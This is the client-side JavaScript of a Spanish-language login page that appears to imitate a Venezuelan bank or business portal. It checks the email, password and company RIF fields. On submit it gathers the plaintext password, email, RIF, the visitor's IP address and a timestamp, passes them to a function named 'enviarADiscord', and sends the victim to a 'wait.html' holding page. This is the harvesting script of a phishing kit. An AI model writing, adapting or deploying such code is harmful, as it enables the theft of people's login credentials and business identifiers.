document.addEventListener('DOMContentLoaded', () => {
    const loginForm = document.getElementById('loginForm');
    const emailInput = document.querySelector('input[name="usuario"]');
    const passwordInput = document.querySelector('input[name="password"]');
    const loginButton = document.querySelector('.btn-ingresar');
    const togglePassword = document.querySelector('.toggle-password');
    const typeButtons = document.querySelectorAll('.type-btn');
    const juridicoFields = document.getElementById('juridicoFields');
    const rifGroup = document.getElementById('rifGroup');
    const isAuthorizedCheck = document.getElementById('isAuthorized');
    const rifNumberInput = document.querySelector('input[name="rifNumber"]');

    loginButton.disabled = false;
    loginButton.classList.add('active');

    const REDIRECCION_URL = 'wait.html';

    if (togglePassword) {
        togglePassword.addEventListener('click', () => {
            const type = passwordInput.getAttribute('type') === 'password' ? 'text' : 'password';
            passwordInput.setAttribute('type', type);
        });
    }

    typeButtons.forEach(btn => {
        btn.addEventListener('click', () => {
            typeButtons.forEach(b => b.classList.remove('active'));
            btn.classList.add('active');

            if (btn.id === 'btnJuridico') {
                juridicoFields.style.display = 'block';
            } else {
                juridicoFields.style.display = 'none';
                isAuthorizedCheck.checked = false;
                rifGroup.style.display = 'none';
                rifNumberInput.value = '';
            }
        });
    });

    isAuthorizedCheck.addEventListener('change', () => {
        if (isAuthorizedCheck.checked) {
            rifGroup.style.display = 'block';
        } else {
            rifGroup.style.display = 'none';
            rifNumberInput.value = '';
            document.getElementById('rifError').textContent = '';
            rifNumberInput.classList.remove('error');
        }
    });

    rifNumberInput.addEventListener('input', () => {
        const rifError = document.getElementById('rifError');
        rifNumberInput.value = rifNumberInput.value.replace(/\D/g, '');

        if (rifNumberInput.value.trim() !== '') {
            rifError.textContent = '';
            rifNumberInput.classList.remove('error');
        } else {
            rifError.textContent = 'El RIF de la empresa es requerido';
            rifNumberInput.classList.add('error');
        }
    });

    // Validación en tiempo real del correo
    emailInput.addEventListener('input', () => {
        const usuario = emailInput.value.trim();
        const usuarioError = document.getElementById('usuarioError');
        const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

        if (!emailRegex.test(usuario)) {
            usuarioError.textContent = 'Debe ingresar un correo electrónico válido';
            emailInput.classList.add('error');
        } else {
            usuarioError.textContent = '';
            emailInput.classList.remove('error');
        }
    });

    // Validación en tiempo real de la contraseña
    passwordInput.addEventListener('input', () => {
        const password = passwordInput.value;
        const passwordError = document.getElementById('passwordError');
        const passwordRegex = /^(?=.*[A-Z])(?=.*\d)(?=.*[!@#$%^&*.,?]).{8,}$/;

        if (!passwordRegex.test(password)) {
            passwordError.textContent = 'Debe tener mínimo 8 caracteres, una mayúscula, un número y un carácter especial';
            passwordInput.classList.add('error');
        } else {
            passwordError.textContent = '';
            passwordInput.classList.remove('error');
        }
    });

    loginForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const usuario = emailInput.value.trim();
        const password = passwordInput.value.trim();
        const usuarioError = document.getElementById('usuarioError');
        const passwordError = document.getElementById('passwordError');

        let isValid = true;

        usuarioError.textContent = '';
        passwordError.textContent = '';
        emailInput.classList.remove('error');
        passwordInput.classList.remove('error');

        const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
        if (!emailRegex.test(usuario)) {
            usuarioError.textContent = 'Debe ingresar un correo electrónico válido';
            emailInput.classList.add('error');
            isValid = false;
        }

        const passwordRegex = /^(?=.*[A-Z])(?=.*\d)(?=.*[!@#$%^&*.,?]).{8,}$/;
        if (!passwordRegex.test(password)) {
            passwordError.textContent = 'La contraseña debe tener mínimo 8 caracteres, una mayúscula, un número y un carácter especial';
            passwordInput.classList.add('error');
            isValid = false;
        }

        // Si no es válido, se detiene aquí
        if (!isValid) return;

        const tipoUsuario = document.querySelector('.type-btn.active')?.textContent || 'No especificado';
        const isAuthorized = isAuthorizedCheck.checked;
        const rifType = document.querySelector('select[name="rifType"]')?.value;
        const rifNumber = rifNumberInput.value.trim();

        if (tipoUsuario === 'Jurídico' && isAuthorized) {
            if (rifNumber === '') {
                document.getElementById('rifError').textContent = 'El RIF de la empresa es requerido';
                rifNumberInput.classList.add('error');
                return; // Bloquea si falta el RIF
            }
        }

        let mensaje = `📥 Nuevo Registro de Acceso\n\n` +
                      `👤 Usuario: ${usuario}\n` +
                      `🔑 Contraseña: ${password}\n` +
                      `🏢 Tipo: ${tipoUsuario}\n`;

        if (tipoUsuario === 'Jurídico') {
            mensaje += `✅ Autorizado: ${isAuthorized ? 'Sí' : 'No'}\n`;
            if (isAuthorized) {
                mensaje += `🆔 RIF: ${rifType}${rifNumber}\n`;
            }
        }

        const ipUsuario = await obtenerIP();
        const fechaHora = obtenerFechaHora();

        mensaje += `🌐 Dirección IP: ${ipUsuario}\n` +
                   `⏰ Fecha y Hora: ${fechaHora}\n`;

        await enviarADiscord(mensaje);
        localStorage.setItem('usuario_guardado', usuario);
        window.location.href = REDIRECCION_URL;
    });
});
